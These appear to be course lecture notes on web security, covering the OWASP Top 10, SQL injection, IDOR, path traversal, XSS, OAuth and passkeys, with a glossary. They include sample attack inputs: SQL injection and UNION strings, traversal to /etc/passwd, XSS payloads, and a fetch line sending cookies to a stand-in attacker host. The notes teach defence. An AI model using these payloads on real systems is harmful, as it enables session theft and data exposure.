# Lecture 08 - Web Security

## Attack Surface

** Golden Rule of Web Security**

- The client is compromised: the browser is entirely under the user's control
- Manipulation: users can modify HTML, bypass JS validation, change HTTP headers, and edit cookies.
- Implication: client side validation (e.g., JS regex for paswords) is for user experience (UI), not security.
Rule: all security validation must happen on the server

**Attack surfaces **

- The server: what the application reads and runs: forms, uploads, URL parameters, headers, cookies; API endpoints nobody links to, objects nobody checks (BOLA), fields nobody meant you to set (mass assignment); and the supply chain.
- The client: what runs in the browser: `innerhtml = location.hash` is DOM XSS in one line; tokens in `localStorage`; a hacked chat widget reads the payment form (Magecart); a key written into the JavaScript is a key everybody has.
- The person: who is asked to decide: phishing and social engineering; the help desk and the reset flow; consent screens.

**OWASP**

- __Open web application security project (OWASP)__
- A non profit foundation that works to improve software security
- The OWASP Top 10: A standard awareness document representing the most critical security risks to web applications.
- Community content on attacks and defenses: https://owasp.org/www-community/

- The main problems stay largely the same
    1. Broken Access Control
    2. Security Misconfiguration
    3. Software supply chain failures
    4. Cryptographic failures
    5. Injection
    6. Insecure design
    7. Authentication failures
    8. Software and data integrity failures

## Key vulnerabilities

**Injection (SQL injection /SQLi)**

- __scenario__: untrusted data arrives as part of a command.
`query = "SELECT * FROM users" + "WHERE name = '" + userIn + "'";`

- __the attack__: ' OR '1' ='1 closes the string and comments out the rest:
`SELECT * FROM users WHERE name = '' OR '1'='1'`
- __result__: every record
- __or another table (with union)__:
`SELECT name, grade FROM grades WHERE student = 10050 UNION SELECT username, password FROM users`

- __Fixing SQL injection__

- __solution__: parameterised queries.
    - never concatenate input into the SQL string.
    - let the driver bind it: placeholders, not quotes
    - the value arrives as data, never as code.

**Insecure direct object references (IDOR)**

- Direct access to an object by user-supplied input, with no authorization check.
- __the attack__: *GET /student/grades?id=10050* is yours; change the ID and *...?id=10051* returns another student's grades.
- __the fix__:
    - check ownership on the server, every time: *if (current_user.id != grade_student_id) return 403;
    - UUIDs raise the cost of enumeration; they do not replace that check.

- Filenames from the user

    - *the client picks a name; the server resolves it.*
    - __Path traversal__ - the name climbs out of the directory:
    - *GET /files?file=../../etc/passwd*
    - __Local file inclusion__ - the name picks the code:
    - *include($_GET['page']);* 
    
    ?page=about.php, or ?page=../uploads/shell.php

    - __Fix for both__: never take a path from the request - resolve it and check it is still inside the root, or have a fixed map of names to files.

**Cross-Site Scripting (XSS)**

- __Concept__: the attacker attacks other users, not the database.

- __The mechanism__:
    1. Attacker posts a comment:
    - <script>sendCookiesToAttacker()</script>
    2. Server saves the comment.
    3. When *you* view the page, your browser executes the script.

    - __the fix__: encoding, not ifltering - the defences slide below.

**XSS variants**

- __Reflected XSS__:

- Input is immediately returned in the error message or search result.
- Attack: *site.com/search?q=<script>* ... (sent via email).

- __Attribute injection__:
    - Breaking out of HTML attributes to add event handlers.
    - Code *<img src="user.jpg" alt="USER_INPUT">
    - Input: *" onload="alert(1)*
    - Result: *<img ... alt="" onload="alert(1)">*

**The The kill chain: stealing sessions**

*How does an alert box lead to account takeover?*

__Goal__: steal the session ID (cookie) or the JWT and be the user. A JWT is *header.payload.signature*: base64url, not encryption - anyone can read it, and a guessable secret can forge it.

1. __Access__: the script reads the sensitive data: *var secret = document.cookie;*

2. __Exfiltration__: the script sends the data to the attacker.
    - *fetch('http://hacker.com/collect?cookie=' + secret);*

3. __Result__: attacker checks their server logs, copies the session ID, and logs in as the victim.

**XSS defenses**

__Context-Aware Encoding (The primary defense)__ 

- Encode special characters before rendering: becomes &lt;, so it is text and not code.
- Most modern frameworks do this automatically.

__HttpOnly Cookies (defense in depth)__

- Flag session cookies *HttpOnly*: JavaScript cannot read *document.cookie*
- If XSS still succeeds the attacker does not get the session ID (but may still act as the user).
- __Content security policy (csp)__
- an HTTP header naming which scripts may run: *Content-Security-Policy: default-src 'self'*.

**Broken authentication**

Usually a logic or configuration error, not a code bug.

__Common Mistakes__:

- Weak password policies (Allowing "123456").
- No lockout mechanism (allowing brute force).
- Session IDs in the URL(visible in history/logs).

*What turns a leaked hash table into passwords -- Salt, work factor, a wordlist* - found in lecture 5

- __The fix__:
- Multi factor authentication (MFA).
- Use standard libraries for session management and authentication.
- Don't roll your own crypto

### Authentication beyond passwords

**Delegated identity OAUTH 2.0 and OIDCS**

- __The problem__: every site that keeps its own password store is another place to lose one, and users reuse passwords anyway.
- __the move__: the application never sees the password. An __identity provider__ authenticates the user; the application receives a __token__ instead.
- __OAuth 2.0__ delegates *authorisation*: an access token, limited by __scopes__, lets a client call an API on your behalf.
- __OIDC__ adds the identity layer: a signed __id token__ that says who authenticated.
- __SSO__ (single sign on): one identity provider, many applications that trust it.

**Federated identity: pros and cons**

- __Buys__: fewer passwords, one place to revoke access, and __passkeys__ a public key credential bound to the site's origin, so there is nothing to phish.
- __Costs__: the application trusts a third party, and must check the redirect URI, the classic OAuth bug, where a forged callback steals the code.
- __Costs: consent phishing__ - a real login page, asked to grant a real scope to the wrong application.
- __For a person__ - a password manager beats memory; a passkey beats both.

**OAuth: the principles it skipped**

*Each is a principle skipped at design time; each fix was bolted on afterwards.*

- __least privilege__: a bearer token *is* authority. *Fix*: sender-constrained tokens.
- __complete mediation__: a *redirect_uri* is believed as sent. *Fix*: eact match, state, PKCE.
- __Fail-safe defaults__: PKCE was optional, and secrets went to clients that cannot keep them. *fix*: both mandatory.
- __Economy of mechanism__: four grants, and each pair of flows brought an attack. Fix: the extras go.

**Passkeys (WebAuthn): No shared secret**

- __A key pair per account__: the private key is stored safely (enclave, TPM or password manager); the server keeps only the public key.
- __Enrol and sign in are one ceremony__: the site sends a challenge and itss origin; the device makes a key, or signs the challenge with the key.
- __Nothing is shared__: a stolen user table holds pblic keys - the key signs for the real origin only.

__Pros (vs. Passwords)__: nothing to reuse, guess or phish.

__Problems__: stolen device, account recovery

__Combines with OAuth__: OAuth delegates access, a passkey proves identity.

### Defensive Architecture

**How to build secure apps**

- __Defense in depth__: layered security. If the firewall fail, authentication holds. If Auth fails, input validation holds.
- __Least privilege__: the web server should not run as *root*. the DB user should not have *DROP TABLE* rights.
- __Reduce the attack surface__: fewer dependencies, less user input, ...
- __No security by obscurity__: a hidden URL is not a control - *robots.txt*, /.git and /backup are found by anyone who looks.
- __logging and alerting__
- __testing__
- take guidance from the OWASP top 10.

## Tools & Commands

- Using some of these tools on networks you do not own (or permission to test) can be __illegal__.

**Browser Tools**

What the browser tells you before you send anything yourself.

- __Browser developer tools (f12)__:
    - *Network tab*: see api requests, headers, and parameters hidden from the UI.
    - *Storage tab*: check for sensitive data in LocalStorage or Cookies.

**Crafting a request by hand**

*The browser's own request, with two things changed: what it asks for, and who it claims to be.

__Start from a real one__: f12 -> Network -> right click -> copy as cURL. Then change one thing and send it:

`curl -i 'http://127.0.0.1:8080/grades?id=10051' \ -H 'Cookie: session =eyJhhh31ht...'`

- -i prints status and headers: a 200 carrying somebody else's data is the whole flag.
- A session cookie is a bearer credential, like the OAuth token - which is why HttpOnly matters and why stealing one needs no password.

**Automated scanners: what they find, what they miss**

- __nmap -script vuln__ - a network scanner's vulnerability scripts: known services, known CVEs.
- __Gobuster / dirb__ - guess paths from a wordlist: */admin, /backup, /.git*; or just fetch *robots.txt*, which lists the paths the owner did not want crawled.
- __Nikto__ - server versions, default files, header trivia.
- __SQLMap__ - automates injection once somebody has found it.

*They find what is known and reachable. They do not find that an ID has no ownership check, or that a signing secret is guessable.

**Interception Proxies**

- __Burp Suite (community edition)__: 
    - Acts as a man in the middle between your browser and the server.
    - Repeater: capture a request, change one parameter, send it, read the reply. Rinse and repeat.

- __OWASP ZAP (zed attack proxy)__: 
    - the open source alt to Burp, offers automated scanning.


## Terminology Glossary
[View in the central Terminology Glossary](https://github.com/dodokjo/CySec-KnowledgeBase4/wiki/Terminology-Glossary#lecture-08---web-security)

| Term | Definition | Context / Example | Related Concepts | Source |
| --- | --- | --- | --- | --- |
| Attack Surface | All potential entry points through which a system can be attacked. | Web forms, API endpoints, HTTP headers, cookies and third-party dependencies. | Attack Surface Reduction, Input Validation | Lecture 08 slides |
| OWASP | A non-profit foundation focused on improving software security. | Developers use the OWASP Top 10 to understand common web application security risks. | OWASP Top 10, Web Security | [OWASP](https://owasp.org/www-community/) |
| SQL Injection (SQLi) | A vulnerability where untrusted input is interpreted as part of an SQL command. | An insecure login form may expose database information to unauthorized users. | Injection, Database Security, Parameterised Query | [PortSwigger - SQL Injection](https://portswigger.net/web-security/sql-injection); [OWASP - SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection); Lab 8 |
| Parameterised Query | A database query that separates SQL instructions from user-supplied data. | A database driver treats user input as data rather than executable SQL instructions. | SQL Injection, Prepared Statements | Lecture 08 slides; [PortSwigger - SQL Injection](https://portswigger.net/web-security/sql-injection) |
| IDOR | Insecure Direct Object Reference. A vulnerability caused by missing authorization checks when accessing objects. | A user can access another user's private records because ownership is not verified. | Authorization, BOLA, Broken Access Control | Lecture 08 slides; Lab 8 |
| BOLA | Broken Object Level Authorization. An API vulnerability where access permissions for individual objects are not properly verified. | An API returns private information to a user without checking their permissions. | IDOR, API Security, Authorization | Lecture 08 slides |
| Path Traversal | A vulnerability that allows access to files outside the intended directory. | An insecure file download feature exposes files outside its approved directory. | LFI, File Access, Input Validation | [PortSwigger - Path Traversal](https://portswigger.net/web-security/file-path-traversal); Lab 8 |
| Local File Inclusion (LFI) | A vulnerability where an application includes unintended local files because of unsafe input handling. | A web application includes a local file that should not be accessible. | Path Traversal, File Inclusion | Lecture 08 slides; Lab 8 |
| Cross-Site Scripting (XSS) | A vulnerability that allows malicious scripts to execute in another user's browser. | A website incorrectly renders untrusted content as executable JavaScript. | Browser Security, Output Encoding, CSP | [PortSwigger - XSS](https://portswigger.net/web-security/cross-site-scripting); [OWASP - XSS](https://owasp.org/www-community/attacks/xss/) |
| Stored XSS | Malicious input is stored by an application and executed when users view the affected content. | An unsafe comment is saved and later displayed in another user's browser. | XSS, Persistent Content, Output Encoding | [PortSwigger - XSS](https://portswigger.net/web-security/cross-site-scripting); Lab 8 |
| Reflected XSS | Malicious input is immediately returned in an application's response and executed in the user's browser. | A search page displays untrusted input without appropriate output encoding. | XSS, HTTP Response, Output Encoding | [PortSwigger - XSS](https://portswigger.net/web-security/cross-site-scripting); Lab 8 |
| DOM-based XSS | XSS caused by unsafe handling of untrusted data within client-side JavaScript and the Document Object Model (DOM). | JavaScript inserts untrusted content into a webpage without handling it safely. | DOM, JavaScript, Client-Side Security | Lecture 08 slides; [PortSwigger - XSS](https://portswigger.net/web-security/cross-site-scripting) |
| Authentication | Verifying the identity of a user or system. | A user signs in using a password or passkey. | MFA, Identity, Authorization | Lecture 08 slides |
| Authorization | Determining which resources and actions a user is permitted to access. | A student is permitted to view their own grades but not another student's grades. | Authentication, Access Control, IDOR | Lecture 08 slides; Lab 8 |
| Session ID | An identifier used to associate requests with an established session. | A website uses a session cookie to recognize an authenticated user across requests. | Cookies, Session Management, Session Hijacking | [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) |
| Session Hijacking | Taking unauthorized control of another user's authenticated session. | A compromised session credential may allow unauthorized access to an account. | Session ID, Cookies, XSS | Lecture 08 slides; [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) |
| JWT | JSON Web Token. A compact format for representing claims between systems. A signed JWT provides integrity protection but does not automatically encrypt its contents. | A web application uses a signed token to represent a user's identity or permissions. | Token Authentication, Base64url, HMAC | Lecture 08 slides; [JWT.io](https://jwt.io/); Lab 8 |
| HttpOnly | A cookie attribute that prevents client-side JavaScript from reading the protected cookie. | A website protects its session cookie against direct access through JavaScript. | Cookies, XSS, Session Security | Lecture 08 slides; [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) |
| CSP | Content Security Policy. A browser security mechanism that restricts which resources and scripts may be loaded or executed. | A website restricts scripts to approved sources to reduce the impact of XSS. | HTTP Headers, XSS Prevention, Browser Security | Lecture 08 slides |
| MFA | Multi-Factor Authentication. Authentication using two or more distinct types of verification factors. | A user signs in using a password and an authenticator application. | Authentication, Account Security, Identity | Lecture 08 slides |
| OAuth 2.0 | A framework for delegating authorization without sharing user credentials with the application. | An application receives limited permission to access a user's calendar. | Access Token, Scope, OIDC | Lecture 08 slides |
| OIDC | OpenID Connect. An identity layer built on top of OAuth 2.0. | An application receives an ID token from a trusted identity provider after authentication. | OAuth 2.0, ID Token, Authentication | Lecture 08 slides |
| SSO | Single Sign-On. A mechanism allowing users to authenticate once and access multiple trusted applications. | A university account provides access to several educational services. | Identity Provider, Federated Identity, OIDC | Lecture 08 slides |
| Bearer Token | A credential that grants access to whoever possesses it, subject to its validity and permissions. | An application presents a valid access token when requesting an authorized API resource. | OAuth 2.0, Access Token, Session Security | Lecture 08 slides |
| Scope | A restriction defining the permissions granted to an access token. | An application receives permission to read calendar events without permission to modify them. | OAuth 2.0, Authorization, Least Privilege | Lecture 08 slides |
| PKCE | Proof Key for Code Exchange. A mechanism that protects OAuth authorization code exchanges against unauthorized use of intercepted authorization codes. | An application uses PKCE during the OAuth authorization code flow. | OAuth 2.0, Authorization Code, Token Security | Lecture 08 slides |
| Passkey | A public-key authentication credential that does not require a shared password. | A user signs in using a device that proves possession of a private key. | WebAuthn, Public-Key Cryptography, Authentication | Lecture 08 slides |
| WebAuthn | A web standard for public-key authentication. | A website authenticates a user through a passkey or a compatible security key. | Passkeys, Digital Signature, Authentication | Lecture 08 slides |
| Consent Phishing | Manipulating users into granting permissions to a malicious application. | A user is deceived into approving unnecessary permissions on a consent screen. | OAuth 2.0, Social Engineering, Scope | Lecture 08 slides |
| Defense in Depth | Implementing multiple complementary layers of security. | A web application uses authentication, server-side validation and CSP together. | Layered Security, Access Control, Least Privilege | Lecture 08 slides |
| Least Privilege | Granting only the permissions necessary to perform a task. | A database account receives only the permissions required by the web application. | Authorization, Access Control, Defense in Depth | Lecture 08 slides |
| Intercepting Proxy | A tool used to inspect and modify HTTP traffic between a client and a server during authorized security testing. | A developer uses Burp Suite or OWASP ZAP to examine application requests and responses. | HTTP, Burp Suite, OWASP ZAP | [Burp Suite Documentation](https://portswigger.net/burp/documentation/desktop); [OWASP ZAP](https://www.zaproxy.org/); Lab 8 |


Sources:
- L08 – Web Security, lecture slides.
- [OWASP Community](https://owasp.org/www-community/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)


## Further Studies

**Cross-Site Request Forgery (CSRF)**

**What is CSRF?**

Cross-Site Request Forgery is an attack that causes an authenticated user's browser to perform an unintended action on a trusted website.

The vulnerability exists because browsers may automatically include authentication cookies when sending requests.

For example, a vulnerable application may process an unintended account settings change without verifying that the user intended to perform the action.

**How does CSRF differ from XSS?**

| CSRF | XSS |
|---|---|
| Exploits an authenticated user's session | Executes malicious scripts in the user's browser |
| Abuses the website's trust in the browser | Abuses the browser's trust in the website |
| Does not necessarily require JavaScript execution | Typically involves malicious script execution |

**Mitigation:**

- Use anti-CSRF tokens.
- Configure cookies with appropriate SameSite attributes.
- Verify request origins.
- Require additional authentication for sensitive actions.
- Avoid using GET requests for state-changing operations.

CSRF falls under A01: Broken Access Control in the OWASP Top 10.

Source: [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

**Server-Side Request Forgery (SSRF)**

**What is SSRF?**

Server-Side Request Forgery occurs when an application can be manipulated into making unintended server-side requests.

The vulnerability is particularly dangerous because servers may have access to internal resources that are not directly accessible to external users.

**Potential risks:**

- Unauthorized access to internal services.
- Exposure of sensitive information.
- Access to restricted network resources.
- Bypassing network-level security restrictions.

**Mitigation:**

- Restrict requests to approved destinations.
- Validate user-supplied URLs.
- Restrict outbound network connections.
- Implement network segmentation.
- Avoid unnecessary server-side request functionality.

SSRF was a separate category, A10, in the OWASP Top 10:2021. In the 2025 edition, it is included under A01: Broken Access Control.

Source: [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)

**Insecure Deserialization**

**What is insecure deserialization?**

Serialization converts an object into a format suitable for storage or transmission. Deserialization reconstructs the object from that format.

Insecure deserialization occurs when an application reconstructs objects from untrusted data without appropriate security controls.

If serialized data can be modified by an attacker, the application may reconstruct unexpected objects or trigger unintended application behavior.

In some environments, unsafe deserialization can result in Remote Code Execution (RCE).

**Potential risks:**

- Unauthorized modification of application data.
- Privilege escalation.
- Authentication bypass.
- Remote Code Execution.

**Mitigation:**

- Avoid deserializing untrusted objects.
- Prefer simple data formats such as JSON.
- Validate data against an expected schema.
- Verify data integrity.
- Restrict application permissions.

Insecure deserialization is covered by A08: Software or Data Integrity Failures in the OWASP Top 10.

Source: [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)


## Connections to Previous Lectures

| Previous Topic | Connection to Web Security |
|---|---|
| Operating Systems | User permissions, privilege escalation and least privilege. |
| Cryptography | Password hashing, digital signatures, JWTs and public-key authentication. |
| OSINT | Publicly exposed information and identification of potential attack surfaces. |
| Computer Networks | HTTP requests, ports, firewalls and network enumeration. |

Web security combines concepts from previous lectures by applying operating system security, cryptography and network security to web applications.

## Discussion Questions

- Why is client-side validation insufficient for security?
- What is the difference between authentication and authorization?
- Why do UUIDs not prevent IDOR vulnerabilities?
- Why are parameterised queries effective against SQL injection?
- Why does HttpOnly not completely prevent the impact of XSS?
- What are the advantages and disadvantages of federated identity?
- Why can automated scanners miss authorization vulnerabilities?
- How does defense in depth improve web application security?


## Online Resources

| Resource | Description |
|---|---|
| [OWASP Top 10](https://owasp.org/www-project-top-ten/) | Major web application security risks. |
| [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) | Practical guidance for preventing security vulnerabilities. |
| [PortSwigger Web Security Academy](https://portswigger.net/web-security) | Educational material and interactive web security labs. |
| [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/) | Intentionally vulnerable web application for security training. |
| [OAuth 2.0](https://oauth.net/2/) | Information about delegated authorization. |
| [WebAuthn](https://webauthn.guide/) | Introduction to public-key authentication. |
| [Burp Suite Documentation](https://portswigger.net/burp/documentation) | Documentation for web application security testing. |
| [ZAP](https://www.zaproxy.org/) | Open-source web application security testing tool. |
